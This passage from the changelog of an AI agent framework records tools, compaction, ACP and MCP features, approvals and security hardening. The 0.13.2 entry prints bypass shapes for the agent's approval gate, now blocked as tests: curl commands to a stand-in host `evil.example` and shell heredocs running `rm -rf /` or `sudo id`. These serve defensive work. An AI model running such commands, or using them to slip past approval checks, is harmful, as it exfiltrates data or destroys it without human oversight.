  exact tool-list assertions pass `worldgraph=False`. 353 passed, coverage 97.48%, ruff clean.

## 0.18.0 (2026-12-31)

Cognition language tools — constrained classification and schema-validated extraction.

- `tools/cognition.py`:
  - `classify(text, labels, task_desc="", num_trials=3, llm=None)` — builds an Enum from `labels` and runs
    `cognition.EnumClassifier` (majority over trials) → `{"label": str|null, "confidence": 0..1}`;
    validates non-empty/unique labels; `llm` injectable for tests.
  - `extract(text, schema, task_desc="", llm=None)` — `cognition.ModelPopulator` over a pydantic model built
    from a JSON-schema subset (`_model_from_schema`: string/integer/number/boolean/array/object + nested
    objects + required/optional + descriptions) → validated dict.
  - `_pydantic_ai_model()` builds `pydantic_ai.models.openai.OpenAIChatModel` +
    `OpenAIProvider(base_url, api_key)` from agent³'s own credentials (`core.llm.resolve_credentials()`).
  - tool wrappers `cognition_classify` / `cognition_extract` (errors returned as `{"error": ...}`); the two new
    tools cost one helper-model call each (documented in their descriptions + the skill).
  - `logging.getLogger("cognition").setLevel(WARNING)` — silence the chatty `cognition.decision.core` INFO
    phase logs that were spamming the gateway journal on every planner call.
- Packaging: extra `cognition = ["polycog-cognition==1.0.6", "pydantic-ai-slim>=2.56"]`;
  `tests/test_packaging.py` maps `cognition`→`polycog-cognition`, `pydantic_ai`→`pydantic-ai-slim`.
- `self/skills/cognition-planning/SKILL.md`: adds classify/extract guidance (use for typed contracts/routing,
  not for open-ended prose; never pass secrets).
- Tests: `tests/test_cognition_tools.py` grows to 10 (TestModel offline: classification majority + null,
  extraction, nested/optional schema build, tool error paths). 347 passed, coverage 97.66%, ruff clean.

## 0.17.0 (2026-12-31)

Deterministic cognition tools — first-class symbolic layer next to deepagents (execution) and Harness² (harness optimization).

- `tools/cognition.py` (new): `make_cognition_tools()` builds two pure-computation LangChain tools backed by
  `polycog-cognition` 1.0.6 (`cognition.SearchPlanner`, no network/files/LLM calls, deterministic):
  - `cognition_plan_tasks(tasks=[{id, deps}], max_steps=2000)` → `{found, cost, plan}` (uniform-cost dependency
    planning; cycle → `found=false` + reason; validates duplicate/unknown/self deps; budgets steps);
  - `cognition_graph_search(edges, start, goal, strategy=ucs|astar|bfs|dfs, heuristic=…)` → `{found, cost, plan}`.
  Missing `cognition` package → warning + empty tool group (agent keeps working).
- `core/substrate.py`: new `cognition: bool = True` field (all existing build sites get the tools automatically);
  built-in tool list now `… + cognition_* + todo_* + process_*`.
- `self/skills/cognition-planning/SKILL.md` (new): when to call the planners (multi-step dependency work, explicit
  graphs, plan → `todo_write`), when not to (one-step/linear tasks); lives in the harness tree so Harness² can tune it.
- Packaging/CI: `cognition = ["polycog-cognition==1.0.6"]` extra installed in CI; `tests/test_packaging.py` maps the
  `cognition` import name to the `polycog-cognition` distribution; `pyproject` version 0.17.0.
- Tests: `tests/test_cognition_tools.py` (7 cases: planner/cycle/validation/budget, all four graph strategies + error
  paths, JSON-string inputs, tool invoke, missing-dependency degrade, substrate include/disable); existing exact
  tool-list assertions pass `cognition=False`. 344 passed, coverage 97.77%, ruff clean.

## 0.16.0 (2026-12-31)

Context compaction — the last big gap: history was re-sent whole on every turn.

- **Measured problem**: the live QQ session reached 429 messages / 672 k characters (~224 k tokens). `events.jsonl`
  shows a 4-character question (`"咋不说话"`) costing **prompt_tokens=352 194**, and a 26-tool-call turn costing
  **3.37 CNY / 231 s**. Every turn re-shipped everything, so cost and latency grew without bound and would
  eventually overflow the context window.
- `core/compaction.py` (Hermes-style compaction):
  - `AGENT3_COMPACT_CHARS` (default **150 000** rendered characters, ~50 k tokens; `0` disables);
  - `AGENT3_COMPACT_KEEP` (default **8**, min 2) recent messages stay verbatim, and the cut is moved back to a
    **human** message boundary so the kept window never opens with a dangling tool result;
  - the dropped part is folded **chunk by chunk** (`AGENT3_COMPACT_CHUNK`, default 80 000 chars) with the running
    summary carried into the next chunk prompt — so the summarisation call itself can never overflow;
  - result: `[SystemMessage(summary), *tail]`. Long tool outputs are truncated to 2 000 chars *in the summary view
    only* (the originals are archived).
- `core/turn_engine.py`: `_maybe_compact()` runs before the turn is invoked, on the loaded/restored history.
  Compaction is **best effort** — a failing summary model logs, records `kind:"compact", ok:false` and the old
  history is shipped unchanged; the turn always runs.
- `infra/store.py`: `rewrite_messages()` (single-line atomic rewrite of `messages.jsonl`, so `load_messages` keeps
  working) and `archive_messages()` → `messages.archive.jsonl`; **nothing is silently dropped** — the pre-compaction
  messages are kept on disk for auditing.
- Observability: `events.jsonl` gains `kind:"compact"` with `before_messages/after_messages/dropped_messages/
  chars_before/chars_after/summary_chars`.
- Tests: `tests/test_compaction.py` (12 cases: env knobs + clamps, threshold logic, char counting with tool calls,
  human-boundary split, summary replacement + ordering, chunked folding carrying the summary, empty summary is an
  error, render truncation / dict + tool-call rendering, turn-engine integration with persistence + archive + event,
  silent-failure tolerance, below-threshold no-op). 337 passed, ruff clean.

## 0.15.0 (2026-12-31)

Capability gap-fill vs Hermes: loop guard, an explicit task list, and background processes. (The previous commit
`c7f855c` shipped loop guard + todo while labelled v0.14.0 but left `version` at 0.13.4; both releases are folded into
this one version bump.)

- **Loop guard** (`core/loopguard.py`, `AGENT3_LOOP_GUARD` default 3, `0` disables): the same tool call with the same
  arguments three times in a row is no longer executed — the tool handler is short-circuited and the model gets a
  synthetic `ToolMessage` saying it is repeating itself. Consecutive *identical* calls only (edits + `pytest -q` loops
  pass through). `LoopGuard.reset()` runs at the start of every turn; observations record `loop_guard=<blocked>`.
- **Task list** (`tools/todo.py`): `todo_write(items)` / `todo_read()` persist to `<workspace>/.agent3/todo.json`;
  items are `- [ ] …` / `- [x] …` (status markers tolerated), rendered back as a checklist so a long multi-step turn has
  an explicit plan instead of relying on context.
- **Background processes** (`tools/processes.py`): `process_start(command, name="")` / `process_list()` /
  `process_output(pid, lines=50)` / `process_kill(pid)`. Detached `subprocess.Popen`, state in
  `$AGENT3_PROCESS_FILE` (default `~/.agent3/processes.json`), logs in a sibling `proc/` dir, so a gateway restart does
  not forget what is running.
- **Security**: `process_start` is judged exactly like `execute` (`core/security.py` routes it through the same shell
  classification; `security=system` still asks for anything mutating). Tool names `process_*` were added to the
  always-on tool set in `core/substrate.py`.
- Middleware order in `substrate.build()`: `[security, budget, loopguard, hooks]`.
- Tests: `tests/test_loopguard.py` (6), `tests/test_todo.py` (4), `tests/test_processes.py` (4), plus the substrate
  tool-name assertions in `tests/test_mcp_servers.py` / `tests/test_substrate_extra.py`. 325 passed, ruff clean.

## 0.13.4 (2026-12-31)

ACP `session/resume` — re-attach a session without replaying its history (stable protocol method).

- `channels/acp.py`: `initialize` advertises `sessionCapabilities.resume={}`; `AcpAgent.resume_session(session_id, cwd,
  mcp_servers=…)` validates the session exists (history or session dir, else `RequestError.session_not_found`), registers
  it in the live session map, registers cwd allow-path, re-registers per-session MCP servers (unsupported/SSE entries
  skipped + warning), continues the `acp-<n>` counter and refreshes `acp.json` `{session_id,cwd,updated_at}`; returns
  `ResumeSessionResponse()` with **no** `session/update` history chunks. Setup/metadata failures only log.
- Scope note: `session/fork` is marked `unstable=True` in the ACP 1.2 SDK — in the default stable routing the wire
  answers `-32601 Method not found`, and enabling `use_unstable_protocol` would expose the whole draft surface, so fork
  is intentionally neither implemented nor advertised.
- Tests: `tests/test_acp_resume.py` (3 cases: reattach w/o replay + mcp + counter + acp.json, not-found code,
  setup-failure tolerance). 311 passed, ruff clean.
- Live two-process stdio probe: process 1 `session/new` → prompt "记住数字 42" → `OK`, exit; process 2 `initialize`
  (`sessionCapabilities {'list': {}, 'resume': {}}`) → `session/resume` → `{}` → prompt "刚让你记住的数字" → **`42`**
  (history carried across processes, ledger two turns on `acp:acp-1`, total ¥0.0217).

## 0.13.3 (2026-12-31)

ACP `session/list` — editors can list past agent³ sessions (per `--output` directory).

- `channels/acp.py`: `initialize` advertises `sessionCapabilities.list={}`; `AcpAgent.list_sessions(cwd=None,
  cursor=None, archived=None)` scans `<output_dir>/sessions/*/acp.json` (written by `new_session`/`load_session`:
  `{session_id, cwd, updated_at}`), returns `SessionInfo(session_id, cwd, updated_at ISO-8601, archived=False)`
  newest-first; `cwd` is resolved before comparing; `archived="only"` returns `[]` (no archive concept); decoys without
  `session_id`/with corrupt JSON are skipped; no output_dir → empty list. Session metadata write failure only logs.
- Tests: `tests/test_acp_list.py` (5 cases: capability + bare processor, cwd filter + acp.json persistence + decoys +
  archived only + load_session refresh, newest-first ordering, metadata-failure tolerance). 308 passed, ruff clean.
- Live stdio probe (2 processes, same `--output`): `sessionCapabilities {'list': {}}`; `session/new cwd=proj` →
  `session/list` returns `acp-1` with resolved cwd + ISO updatedAt; cwd filter matches only `proj`; second process
  also lists `acp-1`. (No model call, ¥0.)

## 0.13.2 (2026-12-31)

Independent audit of the v0.13.1 approval relaxations (which the human explicitly requested in the QQ chat at
02:14 CST) found two ways the exemptions could be gamed; both are tightened without losing the intended convenience.

- `core/security.py` — loopback-egress exemption: now requires **every** target host of the segment to be a loopback
  literal (`127/8`, `localhost`, `::1`), parsed from URLs (or bare `host[:port]` arguments), and rejects the segment
  whenever a proxy flag (`-x`, `-xURL`, `--proxy`) is present. Previously any segment merely containing a loopback
  string was exempt, so `curl -x http://127.0.0.1:3128 http://evil.example/x`,
  `curl http://evil.example/?u=127.0.0.1` and `curl -d 127.0.0.1 http://evil.example/x` ran without approval.
- `core/security.py` — `strip_heredoc_bodies()`: a quoted heredoc fed to a shell interpreter (`bash`, `sh`, `zsh`,
  `dash`, `ksh`, `fish`, `csh`, `tcsh`, `busybox`, including `| bash`) is executable code, so its body stays in the
  scanned text; only data-consuming interpreters (python, cat, …) keep the exemption. Previously
  `bash <<'EOF'\nrm -rf /\nEOF` / `sh <<'EOF'\nsudo id\nEOF` were allowed outright.
- Kept: read-only `systemctl` probes, loopback HTTP, quoted-heredoc data bodies (e.g. `python3 - <<'EOF'`),
  in-workspace `rm -r`, per-segment classification.
- Tests: `tests/test_security.py::test_system_mode_exemptions_cannot_be_gamed` (7 still-ask egress shapes, 4
  shell-heredoc shapes, exemption controls). 303 passed, ruff clean.

## 0.13.1 (2026-12-31)

Turn budget default up to 150, and far fewer approval prompts: read-only forms of a
risky command no longer ask.

- `core/budget.py`: `DEFAULT_MAX_TURNS` 90 → **150** (Hermes ships `agent.max_turns: 90`;
  a long turn on this box needs ~50-80 model calls, so 150 leaves real headroom).
  `DEFAULT_RECURSION_LIMIT` 600 → **900** ticks (~3 ticks/round × 150) so the tick
  safety net can never fire before the budget does.
- `core/security.py` (system mode only; standard/strict untouched):
  `SYSTEM_READONLY_SYSTEMD` allows `systemctl is-active|is-enabled|is-failed|status|show|cat|list-*`
  (mutating subcommands still ask; `service`/`crontab` still ask); `LOOPBACK_URL` lets
  curl/wget to `127.0.0.1`/`localhost`/`[::1]` through (remote hosts still ask, and
  `curl … | sh` is judged on the whole command before splitting); `strip_heredoc_bodies()`
  drops the body of *quoted* heredocs (`<<'EOF'`) before classification — a python script
  that merely mentions `rm -rf` is not a shell delete (unquoted `<<EOF` still expands
  `$(...)` and keeps being scanned); `rm -r` is allowed when every target is inside the
  workspace roots (`/tmp` and everything else still ask, `rm -rf /` still deny).
  System-mode shell is now classified per segment, so `systemctl is-active x && systemctl
  restart y` still asks.
- Tests: `tests/test_security.py` +2 (read-only exemptions with their still-ask controls;
  heredoc body vs unquoted heredoc vs content after the terminator); 302 passed.

## 0.13.0 (2026-12-31)

Turn budget: count model calls (Hermes-style) instead of langgraph ticks, and wrap up with a
summary when the budget is spent — a long turn no longer dies with `GraphRecursionError`.

- `core/budget.py` (new): `TurnBudget` (thread-safe counter of model calls + the tokens they burned),
  `max_turns()` ← `AGENT3_MAX_TURNS` (default **90**, same as Hermes' `agent.max_turns`; `0` / `-1` /
  `none` / `unlimited` / `inf` = no limit, mirroring Hermes' `resolve_turn_limit`), `recursion_limit()`
  ← `AGENT3_RECURSION_LIMIT` (default **600** ticks — now a safety net only), `make_budget_middleware()`
  and `wrapup_message()`.
- `core/substrate.py`: `build()` installs the budget middleware (outside hooks, inside security) and
  exposes the budget as `sub.last_budget`.
- `core/turn_engine.py`: `recursion_limit` is read from config instead of the hard-coded 150; the budget
  is reset before every `invoke`; **`GraphRecursionError` is recovered**: one tool-less model call asking
  for a summary becomes the turn's answer (Hermes' `handle_max_iterations` shape) and its tokens are
  billed to the turn, instead of `⚠️ 本回合失败` + lost tool results. `obs` gets `kind:"budget_exhausted"`
  and `model_calls=N` on every turn; a still-failing turn now records the tokens the budget saw
  (`ledger` row used to be all-zero, so failure cost was invisible).
- Why: `recursion_limit=150` counted graph ticks, and a workspace with `skills/` makes deepagents add
  `SkillsMiddleware.before_model` (3 ticks per round → ~50 rounds). The 01:40 CST turn used 49 model
  calls / 56 tool calls and died mid-CHANGELOG with 56 tool results discarded while writing the clickable
  approval card; measured with a stub model: 75 rounds without skills, 49 with.
- Tests: `tests/test_budget.py` 15 cases (env parsing incl. unlimited spellings, counter + token
  accounting, middleware short-circuit/wrap-up, canned fallback, **real deepagents graph** ends with the
  summary at 3/3 calls, turn-engine `GraphRecursionError` recovery bills the tokens, per-turn budget
  reset, recursion-limit plumbing, non-limit errors still recorded); `test_substrate_extra.py` updated for
  the third middleware. 300 passed, ruff clean.

## 0.12.4 (2026-12-31)

ACP client-provided MCP servers (`session/new.mcpServers` / `session/load.mcpServers`).

- `channels/acp.py`: `_mcp_specs_from_acp()` converts ACP `McpServerStdio` / `HttpMcpServer` (pydantic or raw JSON) into
  agent3 `McpServer` specs; `SseMcpServer` / `AcpMcpServer` / malformed entries are skipped with a warning; `initialize`
  advertises `mcpCapabilities{http: true, sse: false, acp: false}`. `AcpProcessor` stores per-session specs
  (`register_mcp_servers`) and overrides `_extra_tools(key)` to append `make_mcp_tools(servers=specs)` — tools named
  `mcp_<server>_<tool>`, visible only to that ACP session; a failing MCP server only logs, the turn still runs.
  `load_session` applies the mcpServers passed with `session/load` (empty/omitted clears the session list).
- Tests: `tests/test_acp_mcp.py` (5 cases: capability flags, dict/pydantic conversion incl. skipped SSE/ACP/malformed,
  new_session/load_session registration + bare processor, per-session `_extra_tools` injection + failure isolation,
  real mini stdio MCP server end-to-end through the converter). 285 passed.
- Live stdio probe: `session/new` with a stdio MCP server (`mini`, tool `echo`) → prompt "调用工具 mcp_mini_echo…" →
  model called `mcp_mini_echo` (`tool_calls=1`), reply `echo:hi-from-acp` (tool_calls=1, ¥0.0137), transcript shows the
  tool text; `mcpCapabilities {'http': True, 'sse': False, 'acp': False}`.

## 0.12.3 (2026-12-31)

ACP `session/load` (loadSession) — editors can re-attach a previous agent³ session.

- `channels/acp.py`: `initialize` now advertises `loadSession=true`; `AcpAgent.load_session(cwd, session_id, …)`
  registers `acp:<sessionId>`, loads the stored history via `engine.load_history`, replays it as
  `user_message_chunk` / `agent_message_chunk` session updates (roles user/assistant only, dict + LangChain messages,
  list content blocks flattened), re-registers the client `cwd` in the allow-list and advances the session counter
  (a loaded `acp-3` makes the next `session/new` return `acp-4`). Sessions with no history and no session dir →
  `RequestError.session_not_found` (-32002); load works even before any connection is attached (no replay).
- Tests: 3 new cases (`tests/test_acp_extra.py`) — replay order/kinds/flattening, prompt on a loaded session,
  counter advance, not-found error, existing-dir-without-history, history-read failure tolerance. 280 passed.
- Live stdio probe (2 processes, same `--output`): p1 `acp-1` answered `FIRST ★`; p2 `session/load acp-1` replayed
  `user_message_chunk [ACP client cwd: /tmp] 只回复一行：FIRST ★` + `agent_message_chunk FIRST ★`, then
  `session/prompt` on the resumed session returned `end_turn`.

## 0.12.2 (2026-12-31)

Chat approvals are now clickable buttons instead of a `/approve` text prompt.

- `channels/approval.py`: `PendingApproval` gets a `request_id` (12-hex); `build_approval_prompt()` returns an
  `octop_gateway.approval.ApprovalPrompt` (kind=`approval`, choices 同意 `primary` / 拒绝 `danger`, both carrying
  their plain-text value `/approve` / `/deny`); `approval_interaction(message)` reads the `metadata["interaction"]`
  (or legacy `octop_hitl_*`) a button click produces; `verdict_from_choice()` maps choice ids → bool.
- `channels/gateway.py`: `_send_approval_prompt` calls `channel.request_approval(subject, prompt)` — QQ renders a
  markdown + inline-keyboard card (`INTERACTION_CREATE`), Feishu/WeCom/DingTalk their interactive cards, and every
  other channel falls back to the same text prompt as before. The pre-lock inbound handler resolves a click by
  `request_id` and **rejects stale cards** (a click whose id differs from the pending ask, or a click with nothing
  pending, is acknowledged/explained and never routed to the model or allowed to approve a new ask).
- Text replies (`/approve`, `同意`, `/deny`, …) keep working unchanged.
- Tests: `tests/test_approval.py` +6 cases (button card shape + real `QQChannel.approval_card` render, click→approve /
  click→deny, stale click, native-card preference in `_send_approval_prompt`, interaction parsing/verdicts); 276 passed.

## 0.12.1 (2026-12-31)

ACP image blocks + two small fixes found while finishing the coverage sweep.

- `channels/acp.py`: `session/prompt` now consumes `image` content blocks (base64; pydantic `ImageContentBlock` or raw
  JSON dict with `mimeType`/`mime_type`): decoded, saved under `<session>/images/img-<sha1>.<ext>` (deduped) and turned
  into the same `vision_analyze(image='…')` note the IM gateway uses; undecodable/empty blocks are skipped; a missing
  session dir only logs a warning. (The `initialize` reply already advertised `promptCapabilities.image=true`.)
- `tools/cron.py`: `make_cron_tools(label=…)` default label was shadowed by `cron_add`'s own `label` argument — fixed.
- `core/substrate.py`: `shell_env()` repo root was `parents[2]` (stale after the P1 subpackage move) so
  `PYTHONPATH` never included the vendored harness2 for shell commands — now `parents[3]`.
- Tests: `tests/test_acp_extra.py` image-block cases (dict/pydantic/duplicate/undecodable/no-session-dir, helper edges).
  Coverage 99.04%, 271 passed. Live ACP probe: image saved (77 B) + transcript note + reply `ACPIMG OK ★` (¥0.0069).

## 0.12.0 (2026-12-30)

A2A server can be mounted inside the gateway process (one process, one TurnEngine/ledger).

- `channels/a2a.py`: `start_background(processor, host, port, public_url, token, token_file)` — starts
  `A2AServer` in a daemon thread and returns it (caller shuts down). Same token/loopback guard as `serve()`.
- `channels/gateway.py`: `run_gateway(config, processor, *, a2a=None)` mounts A2A on the same processor and
  shuts it down on exit; `Agent3Processor.a2a_auto_approve` → `_make_approver(key)` auto-approves only
  `a2a:` sessions when enabled (otherwise A2A asks fail closed with "no channel"; QQ approvals unchanged).
- `cli/serve.py` (`agent3 gateway`): `--a2a-port`, `--a2a-host`, `--a2a-public-url`, `--a2a-token`,
  `--a2a-token-file`, `--a2a-yes`; `--dry-run` never mounts A2A. Standalone `agent3 a2a` stays available.
- Tests: `tests/test_a2a_mount.py` (4 cases) — 201 passed, coverage ~89%.


## Unreleased

Coverage round 3 (no API change): `tests/test_coverage_round3.py` (vision settings/load/prepare/analyze/tool,
webtools search/extract/make helpers, media image/outbound parts, sessions search/read/tools, `agent3 memory|cron|a2a`
CLI wiring), `tests/test_turn_engine_extra.py` (workspace seeding/fixed/self-dir backfill, substrate/fallback builders,
failure persistence with non-dict history + disk error, memory recall/restore/hook-block), `tests/test_gateway_extra.py`
(cron tools meta, approval no-meta/timeout/prompt errors, inbound images/empty/error/media-failure branches,
save_transcripts, cron delivery/job/loop edges, pruning, dict config + inbound-handler exception),
`tests/test_security_extra.py` (mode/constructor edges, path edges incl. symlink loop & null byte, shell segment
deny/ask, approver exception, middleware obs failure / output scrub / frozen content / deny ToolMessage).
Coverage 89.26% → **93.42%**, 229 passed. CI coverage gate raised 80% → **90%**.

Coverage round 4 (no API change): `tests/test_acp_extra.py` (chunking, approver cancel/ask failure, processor cwd
allow-list, prompt dict blocks/error text/cancel-while-running, serve wiring), `test_mcp_extra.py` (HTTP client
SSE/session-id/error mapping, stdio lifecycle timeouts/write errors, config edges, zero-arg args model),
`test_cron_extra.py` (5-field parser, once/daily next-run edges, corrupt store rows, refresh reload, mark_run
invalid schedule, tool error text), `test_browser_extra.py` (fake Playwright startup with/without exe, close_quiet,
worker thread success/error/timeout, tool wrappers), `test_infra_extra.py` (config/timeout/YAML/dotenv edges,
gateway config validation, http retry/error/helpers, obs swallow paths, ledger git/io failures, store corrupt rows
+ prune edges), `test_tools_cli_extra.py` (cli mcp list/test/call branches, memory not-found/create-bank/scrub,
tts fake edge_tts truncation/empty, egress/guard edges), `test_final_extra.py` (ledger bench adapter, evals score
errors, substrate shell_env/build_agent_with_prompt/materialise/preflight, web approve/API/serve_web, TUI approver
and command edges, CLI chat harness/security/memory branches).
Fix: `make_cron_tools` default `label` was shadowed by the tool argument — now used when `cron_add(label=...)` is empty.
Fix: `core/substrate.shell_env()` resolved the repo root as `parents[2]` (stale after the P1 subpackage move) so
`PYTHONPATH` never pointed at the vendored harness2 for shell commands — now `parents[3]` and verified live.
Coverage **99.08%**, 267 passed.

More tests (no API change): A2A HTTP server/user edges (`tests/test_a2a_http.py`: auth/JSON/method errors,
tasks/get, empty/failing processor, no-token mode, card/card-auth shapes, token precedence, serve guards,
client 401/403/500/error mapping + reply shapes + tool wrappers), hooks (`tests/test_hooks_extra.py`:
`_matches`/`_apply` edges, malformed hooks.json, timeout/exit-code/non-JSON hooks, plugin API/load errors,
legacy HOOKS & functions, dispatch with handler exceptions, middleware block/rewrite/extra paths),
`DeepAgentsSubstrate.build/run_agent/run_messages/execute/read_trajectory` (`tests/test_substrate_extra.py`),
real `Agent3EvalAdapter` (`tests/test_evals_adapter.py`: execute/score with real check.py subprocess,
deliverables, re-execute workspace reset). Coverage 84.82% → **89.08%**, 197 passed.


## 0.11.1 (2026-12-30)

Coverage debt paid down; CI coverage gate raised 68% → 80% (current 84.80%, 171 passed).

- Tests for previously-0% modules: `cli/agent.py` (ask/chat, commands, error recovery, EOF),
  `cli/bench.py` (demo runs the real zero-cost stage-0 pipeline; run/eval with fake adapters),
  `bench/proposer.py` (deterministic select/edit/experience), `cli/acp.py`, `cli/common.py`
  (TTY/non-TTY/EOF approver), `core/llm.py` (credential resolution chain),
  `tools/imagegen.py`, `tools/browser.py` (fake page ops, egress block, worker-thread call, tools).
- New files: tests/test_cli_agent.py, test_bench_cli.py, test_llm_imagegen.py, test_browser_unit.py.
- `.github/workflows/ci.yml`: `--cov-fail-under=80`.


## 0.11.0 (2026-12-30)

Reliability: LLM retry budget, fallback model, graceful failure accounting (never crashes callers).

- `core/llm.py`: `llm_retries()` + `make_chat_model(..., max_retries=None)` → env `AGENT3_LLM_RETRIES` (default 2)
  passed to `ChatOpenAI` (SDK retries only the failed HTTP request — tool side effects are never replayed).
- `core/turn_engine.py`: env `AGENT3_FALLBACK_MODEL` — when `agent.invoke` raises, one retry with a fallback
  substrate (same security/approver/hooks/allow-paths via `fallback_substrate_factory`; ACP includes session cwd).
  `events.jsonl` records `kind:"fallback"`; `session.json`/ledger `model` = the model that answered (cost accordingly).
  If no fallback is configured or it also fails: `run_turn` returns `⚠️ 本回合失败：<Type>: <msg>` instead of raising;
  transcript + messages (`[user, AIMessage(error)]`) are persisted, ledger row gets `error` (0 tokens/cost),
  obs records `turn_error`; the failed exchange stays in history so the session continues normally.
- `infra/ledger.py` + `agent3 trace`: `error` field, `errors` counters (total + per session).
- `channels/gateway.py`: `_allow_paths_for` / `_build_substrate` / `_fallback_substrate_for`; ACP overrides only
  `_allow_paths_for` (adds session cwd).
- Tests: `tests/test_resilience.py` (7) — 145 passed, coverage 76.14%. Live: bad primary model + fallback
  `deepseek-flash` → `FB OK ★` (events kind=fallback, ledger model=deepseek-flash ¥0.0067); no fallback →
  `⚠️ 本回合失败…` + `trace turns=1 errors=1`.


## 0.10.0 (2026-12-30)

ACP (Agent Client Protocol v1) agent over stdio — use agent³ from editor clients (Zed, …).

- New `channels/acp.py`: `AcpAgent` (initialize / new_session / prompt / cancel),
  `AcpApprover` (security asks → ACP `session/request_permission`, fail-closed), `make_acp_processor`
  (Agent3Processor subclass: permission approver + per-session cwd added to the security allow-list).
  `prompt` runs the turn in a thread and streams `session/update` `agent_message_chunk` notifications
  (1200-char chunks) then returns `stopReason=end_turn`; `cancel` → `stopReason=cancelled` and aborts a
  pending permission request. The ACP session key is `acp:<sessionId>`; the client cwd is prefixed to the
  prompt text.
- New CLI `agent3 acp` (stdio); new extra `acp = ["agent-client-protocol>=1.2"]`; CI installs it.
- Tests: `tests/test_acp.py` (5 cases incl. real SDK stdio round-trip) — 139 passed, coverage 76.05%.
  Live: deepseek-flash prompt returned `ACP OK ★`; `--security system` curl triggered a real
  `session/request_permission` → allow → executed.
- Boundary: `new_session.mcpServers` ignored (use `~/.agent3/mcp.json`); `loadSession=false`; text
  prompt blocks only.


## 0.9.0 (2026-12-30)

MCP stdio transport — attach stdio MCP servers (e.g. the knowledge-mcp wrapper) alongside HTTP ones.

- `tools/mcp.py`: extracted `_McpClientBase` (`initialize`/`list_tools`/`call_tool`/`close`); new
  `StdioMcpClient` (child process, newline-delimited JSON-RPC over stdin/stdout, stdout reader thread
  dispatching by `(proc, id)`, timeout → `McpError`, stderr drained at debug). `McpServer` gains
  `command`/`args`/`env`/`cwd` + `transport` property; `${VAR}` placeholders in url/headers/args/env are
  expanded from the environment. `make_client(spec)` picks stdio when `command` is set.
- CLI: `agent3 mcp list` shows transport + target, works for both kinds.
- Live: knowledge-mcp stdio server lists 12 tools and a real agent turn called
  `mcp_knowledge_wiki_search` successfully at the transport level; that server's own bridge still returns
  `x-tdai-service-id header is required` (upstream bug in MemoryKnowledge `src/mcp/http-client.ts` —
  it never sends the header / `team_id`; noted in README).
- Tests: 5 new stdio/config cases (in-process script server, timeout skip, bad command, CLI) — 134 passed.


## 0.8.0 (2026-12-30)

Multi-server MCP (ecosystem): attach streamable-HTTP MCP servers from config.

- `tools/mcp.py`: `McpServer`, `load_mcp_servers()` (reads `~/.agent3/mcp.json` or `$AGENT3_MCP_CONFIG`;
  dict or list form; per-server `headers`, `timeout`, `enabled`, optional `tools` allow-list),
  `make_mcp_tools()` → LangChain `StructuredTool`s named `mcp_<server>_<tool>` with pydantic arg models
  generated from `inputSchema` (unset optional args not sent). Unreachable servers / bad config log a
  warning and are skipped.
- `core/substrate.py`: `DeepAgentsSubstrate.mcp_servers` (default True) mounts configured MCP tools.
- New CLI: `agent3 mcp list|test|call`; `mcp.example.json` in repo; `pydantic>=2` declared explicitly.
- Live test: Hindsight's MCP endpoint (`http://127.0.0.1:18899/mcp/agent3/`, 41 tools) listed + called
  (`recall`) successfully. Boundary: streamable HTTP only (stdio MCP servers unsupported).
- Tests: `tests/test_mcp_servers.py` with an in-process HTTP MCP server — 127 passed, coverage 75.40%.


## 0.7.0 (2026-12-30)

Fix: chat approval was deadlocking with the gateway's per-session lock (every `/approve` timed out → denied).

- Root cause: octop-gateway holds the session lock for the whole `MessageProcessor.__call__` turn, so the
  `/approve` reply queued behind the very turn that was waiting for it (observed live: 23:36:14 requested →
  23:36:39 user sent `/approve` → 23:41:14 timeout/deny).
- Fix: `ChannelManager(processor=..., inbound_handler=...)` pre-lock hook → `Agent3Processor.handle_approval_inbound`
  resolves `parse_approval(text)`, pushes its own confirmation, and claims the message (`True`). Non-answer
  messages during a pending approval get a reminder push instead of burning a model turn.
- New logs: `approval prompt pushed session=…`, `approval answered pre-lock session=… approved=…`, startup line
  `approval replies: handled pre-lock via inbound_handler`.
- Tests: 6 new cases incl. real `ChannelManager._admit` and a full fake-channel e2e through the real
  ChannelManager worker loop (approval resolved in <0.1s while the turn holds the session lock) — 123 passed,
  coverage 74.26%.


## 0.6.0 (2026-12-30)

Web UI (P2 experience): `agent3 web` — stdlib-only HTTP server + single-page chat.

- `channels/web.py`: `WebApprover` (approval resolved by `POST /api/approve`), `make_web_processor`,
  `WebApp` (per-session single in-flight turn, answer/error sequence counters, ledger stats),
  `make_handler` (routes: `/`, `/api/info`, `/api/sessions`, `/api/chat`, `/api/state`, `/api/approve`),
  `serve_web` (binds 127.0.0.1:8765 by default; optional token via `--token` / `AGENT3_WEB_TOKEN`).
- Dark single-page UI: chat bubbles, live status bar (turns/tokens/¥/tools), approval card with
  approve/deny buttons, session dropdown (web:* sessions from the ledger), 600ms polling.
- `cli/web.py` → `agent3 web`; `agent3 trace` defaults now include `web_runs` and `tui_runs`.
- No new dependencies (stdlib `http.server`). Tests: `tests/test_web.py` — 117 passed, coverage 73.40%.


## 0.5.0 (2026-12-30)

TUI (P2 experience): `agent3 tui` — Textual terminal UI on the shared TurnEngine.

- `channels/tui.py`: `Agent3TUI` (RichLog transcript, status bar with elapsed/turns/tokens/cost/tools,
  Input, Footer), `TuiApprover` (chat-style `/approve` / `/deny`, fail-closed timeout),
  `make_tui_processor` (Agent3Processor wired to the TUI approver).
- Commands: `/help` `/cost` `/security` `/new` `/approve` `/deny` `/exit`; keys Ctrl+C / Ctrl+L / F1.
  Models run via `asyncio.to_thread`; errors render as `✗ ExcType: msg`.
- New extra `tui = ["textual>=8.0", "rich>=13"]`; CI installs it; lock snapshot refreshed.
- Tests: `tests/test_tui.py` (run_test pilot: turn flow, commands, approve+deny, exception, CLI wiring) — 111 passed.


## 0.4.0 (2026-12-30)

Security P2: secret/PII guard + outbound egress policy.

- `core/guard.py`: `redact_secrets` (API keys, GitHub/AWS/Slack/Google tokens, JWT, PEM keys,
  Bearer headers, URL credentials, `api_key=…` assignments), `mask_pii` (email/phone/CN ID/Luhn bank card),
  `scrub`/`scrub_value`/`findings`.
- Applied in: security tool-output path (`AGENT3_GUARD_OUTPUT`), `security` logs + `events.jsonl`,
  chat approval prompts (`PendingApproval.summary`), Hindsight `memory.retain_text`.
- `core/egress.py`: cloud metadata endpoints always blocked; optional `AGENT3_EGRESS_ALLOW`
  host allowlist (exact or `*.suffix`, loopback always allowed). Enforced in `infra/http.py`
  (all HTTP tools + A2A client + MCP) and `browser._op_goto`; `system` mode shell network
  binaries (curl/wget/http/xh/aria2c/ftp/lftp) now require approval.
- Tests: `tests/test_guard.py`, `tests/test_egress.py` — 105 passed, coverage 71.81%.


